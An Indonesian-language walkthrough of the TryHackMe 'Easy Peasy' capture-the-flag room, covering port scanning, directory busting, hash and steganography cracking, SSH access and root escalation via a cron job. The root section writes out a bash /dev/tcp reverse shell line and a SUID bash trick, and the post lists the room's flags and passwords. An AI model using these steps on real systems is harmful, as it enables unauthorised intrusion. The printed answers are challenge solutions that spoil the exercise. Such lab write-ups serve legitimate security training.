---
title: TryHackMe Easy Peasy Challenge | Full Walkthrough
tags: [Boot2Root, Linux, TryHackMe, Web Exploitation]

---

# <center>TryHackMe Easy Peasy Challenge <br> Full Walkthrough</center>

> Description: Practice using tools such as Nmap and GoBuster to locate a hidden directory to get initial access to a vulnerable machine. Then escalate your privileges through a vulnerable cronjob.
> Difficulty: Easy
> Room URL: [TryHackMe Easy Peasy Room](https://tryhackme.com/room/easypeasyctf)

Kali ini kita akan mencoba menyelesaikan room Boot2Root easy dari platform TryHackMe lagi. Pada room ini sebenarnya kita diberikan step bby step untuk mencari jawaban atas setiap pertanyaannya, seperti menggunakan tools apa untuk melakukan apa, namun disini saya tidak akan mengikuti itu sepenuhnya karena pada dasarnya kita dibebaskan untuk menggunakan tool apapun yang kita mau. Dan saya akan menggunakan tool yang menurut saya lebih efisien daripada tool yang di sarankan oleh platform.

## Task 1: Enumeration through Nmap
> Deploy the machine attached to this task and use nmap to enumerate it.

Pada task ini kita diminta untuk enumerasi terlebih dahulu dan mengumpulkan informasi mengenai target yang akan kita serang sebelum melakukan eksploitasi lebih lanjut.
### Q1: How many ports are open?
Kita dapat melakukan port scanning menggunakan nmap, dengan setting range 0 - 65535.
```bash!
nmap -sCV -O -A -T5 -p0-65535 <machine_ip> -oN <filename_to_save_result.txt>
```
![image](https://hackmd.io/_uploads/r14KMjY7We.png)

Kita bisa lihat disini ada 3 port yang terbuka yaitu:
- 80
- 6498
- 65524 
#### Answer: ```3```

### Q2: What is the version of nginx?
Dari hasil nmap tadi, kita dapat info bahwa nginx yang dijalankan pada port 80 disini adalah nginx versi 1.16.1.
![image](https://hackmd.io/_uploads/SkByQjYmWx.png)

#### Answer: ```1.16.1```

### Q3: What is running on the highest port?
Kita juga bisa lihat/dapat informasi untuk pertanyaan ini dari hasil nmap kita yang pertama, dimana angka port tertinggi ada pada angka 65524 dan port tersebut menjalankan Apache.
![image](https://hackmd.io/_uploads/HJ3MQsFmZe.png)

#### Answer: ```Apache```

## Task 2: Compromising the machine
> Now you've enumerated the machine, answer questions and compromise it!

Kita diminta untuk melakukan enumerasi yaitu melakukan listing dan mengecek direktori dan file - file apa saja yang terekspos dan dapat dilihat secara publik tanpa memerlukan akses/perizinan khusus.

### Q4: Using GoBuster, find flag 1.
Kita disini akan melakukan directory busting, untuk menemukan direktori tersembunyi pada web server.
Namun disini saya tidak menggunakan GoBuster, saya menggunakan [**feroxbuster**](https://github.com/epi052/feroxbuster) karena memiliki performa lebih cepat, fitur recursive scanning, serta output yang lebih informatif.
```bash!
feroxbuster --url "http://<machine_ip>" --wordlist </path/to/wordlist> --threads 100 --scan-dir-listings
```
Penjelasan parameter:
- `--url` menentukan target web server.
- `--wordlist` berisi daftar direktori/file yang diuji.
- `--threads 100` mempercepat scanning dengan request paralel.
- `--scan-dir-listings` memanfaatkan directory listing yang aktif.

![image](https://hackmd.io/_uploads/H1Ey8iYQ-x.png)

Dari hasil scanning pertama kita, kita mendapatkan ada endpoint hidden, saat diakses kita akan dapat gambar seperti ini

![image](https://hackmd.io/_uploads/H1FiIiKXZg.png)

Terlihat sedikit mencurigakan, coba kita lihat source codenya,
![image](https://hackmd.io/_uploads/rJ_TIsYQbx.png)

Kita tidak menemukan apapun ternyata pada page ini. Selanjutnya kita bisa coba cek pada endpoint/route ```/hidden/whatever```.

![image (1)](https://hackmd.io/_uploads/r1XtwsFQZx.png)

Terlihat tidak ada yang aneh, kita coba lihat pada source codenya,
![image](https://hackmd.io/_uploads/rkhcvjF7Ze.png)

Ada string yang menarik disana, string itu dibungkus dengan tag p, dan dengan attribute hidden untuk menyembunyikannya ketika di render.
Stringnya terlihat di encode menggunakan base64, kita akan decode dan dapatkan flagnya,
![image](https://hackmd.io/_uploads/ryQJuoYQbe.png)
#### Answer: `flag{f1rs7_fl4g}`

### Q5: Further enumerate the machine, what is flag 2?
Untuk flag kedua ini, kita dapat temukan flagnya pada file robots.txt dari web pada port ```65524```.
![image](https://hackmd.io/_uploads/HkP_uiY7Wx.png)

Flagnya terlihat di enkripsi/encode dengan hashing.
Disini saya akan menggunakan hashes.com untuk melakukan hash cracking.
![image](https://hackmd.io/_uploads/rkR2uoKQZe.png)

#### Answer: `flag{1m_s3c0nd_fl4g}`

### Q6: Crack the hash with easypeasy.txt, What is the flag 3?
Untuk flag ke 3 ini, kita perlu membuka web di port 65524, dan melihat source code dari page itu. Disana kita akan menemukan flag di sela - sela kode yang lain,
![image](https://hackmd.io/_uploads/BJGKKotXbl.png)

#### Answer: `flag{9fdafbd64c47471a8f54cd3fc64cd312}`

### Q7: What is the hidden directory?
Untuk jawaban pertanyaan ini, sumbernya sama yaitu source code dari page pada web dengan port```` 65524````.
![image](https://hackmd.io/_uploads/rkvoFiFQ-x.png)
String di encode menggunakan base62, kita langsung deocde saja, disini saya menggunakan cyberchef.io untuk melakukan decode base62.
![image](https://hackmd.io/_uploads/SkR8KiFQWx.png)

#### Answer: `/n0th1ng3ls3m4tt3r`

### Q8: Using the wordlist that provided to you in this task crack the hash, what is the password?
Jka kita buka directory yang sebelumnya kita decode, kita akan mendapati page yang berisikan gambar2 matrix,

![2-image (1)](https://hackmd.io/_uploads/SJbeRzc7bl.png)

Jika kita coba lihat source code dari page ini, kita akan mendapati 2 hal, yaitu file gambar, dan juga string hasil dari hashing.
![image](https://hackmd.io/_uploads/HyQQ0G9Qbe.png)

Kita akan decode string itu, dan dapatkan jawabannya.
Disini saya melakukan decode dengan menggunakan [md5hashing.net](https://md5hashing.net/hash)
![image](https://hackmd.io/_uploads/HJFO0fcX-g.png)

#### Answer: `mypasswordforthatjob`

### Q9: What is the password to login to the machine via SSH?
Kita download gambar matrix yang sebelumnya kita temukan pada source code `/n0th1ng3ls3m4tt3r`. Dan kita coba buka/lihat isi dari file tersebut, apabila berisi teks/informasi tersembunyi. 
Disini saya akan menggunakan tool [stegseek](https://github.com/RickdeJager/stegseek) dan saya menggunakan wordlist yang disediakan TryHackMe untuk mencoba cracking passwordnya,
```bash!
stegseek codebinarypixabay.jpg easypeasy.txt
```
![image](https://hackmd.io/_uploads/rkF417cmbg.png)

Ditemukan ada file `secrettext.txt`, dan filenya tersimpan sebagai `binarycodepixabay.jpg.out` kita coba cek isinya,
```bash!
cat binarycodepixabay.jpg.out
```
![image](https://hackmd.io/_uploads/HygvkQcQbl.png)

Dan Ternyata benar saja bahwa file ini berisikan kredensial rahasia, disini kita mendapatkan username dan password dari SSH nya, namun passwordnya masih dalam bentuk binary, kita akan convert itu kembali menjadi bentuk ASCII.
![image](https://hackmd.io/_uploads/BJD2JmqmZx.png)

#### Answer: `iconvertedmypasswordtobinary`

### Q10: What is the user flag?
Selanjutnya kita tinggal masuk ke SSH nya melalui port 6498, menggunakan user dan password yang sudah kita temukan di awal,
![image](https://hackmd.io/_uploads/ryzWlm5mWg.png)

Lalu kita tinggal cek apakah ada file user.txt dan kita tinggal lihat isinya untuk dapatkan flagnya,
![image](https://hackmd.io/_uploads/BySk7mqmbx.png)

Sepertinya disini flagnya di enkripsi lagi, namun kali ini terlihat lebih sederhana, enkripsinya terlihat seperti hasil dari enkripsi ROT13, kita akan coba decode itu dan dapatkan plaintext flagnya,
![image](https://hackmd.io/_uploads/H1WVxQqmZg.png)

#### Answer: `flag{n0wits33msn0rm4l}`

### Q11: What is the root flag?
Untuk dapatkan root, kita akan coba cek kedalam cronjobnya, karena di deskripsi soal disinggung bahwa ada cronjob yang harus kita eksploitasi,
```bash!
cat /etc/cronjob
```
![image](https://hackmd.io/_uploads/SJjyfQ9QZl.png)

Terlihat ada beberapa cronjob, dan ada 1 cronjob yang tidak di set waktunya, yang berarti itu tidak akan dijalankan. Dan saat di cek isi filenya, ternyata file itu akan dijalankan sebagai root. Kita akan masukkan command reverse shell kedalamnya dan dapatkan shell rootnnya di reverse shell.
Disini saya menggunakan revshells.com untuk generate payload reverse shellnya,
```bash!
bash -i >& /dev/tcp/<local_shell_ip>/<listener_port> 0>&1
chmod +s /bin/bash
```
![image](https://hackmd.io/_uploads/SkXQX7q7-e.png)

Selanjutnya kita akan buka portnya dengan netcat pada shell kita,
![image](https://hackmd.io/_uploads/SyY_QXc7We.png)

Lalu kita tinggal jalankan file cronjobnya dan cek pada shell listener kita apakah shell sudah tersambung,
![image](https://hackmd.io/_uploads/SJo5Xm5m-g.png)
![image](https://hackmd.io/_uploads/r1fj7QqQZx.png)

Setelah itu kita akan lakukan shell stabilizing dan dapatkan shell root sekaligus,
```bash!
python3 -c 'import os; os.execl("/bin/bash", "bash", "-p")'
```
![image](https://hackmd.io/_uploads/Hy6CmmqXWx.png)

Dan kita sudah dapatkan file root, kita tinggal masuk dan cek direktori root untuk mencari file flagnya,
![image](https://hackmd.io/_uploads/HkwMN797Zx.png)

#### Answer: `flag{63a9f0ea7bb98050796b649e85481845}`

## Conclusion:
Room ini mengajarkan kita alur dasar dalam hacking/pentesting, yaitu mulai dari tahapan Reconnaissance -> Enumeration -> Gaining Access hingga pada tahapan Exploitation.
Kita juga menggunakan berbagai tool yang umum dipakai dalam proses pentesting seperti nmap, feroxbuster(walaupun pada soal diminta menggunakan gobuster), ssh, dan tool pendukung lainnya.

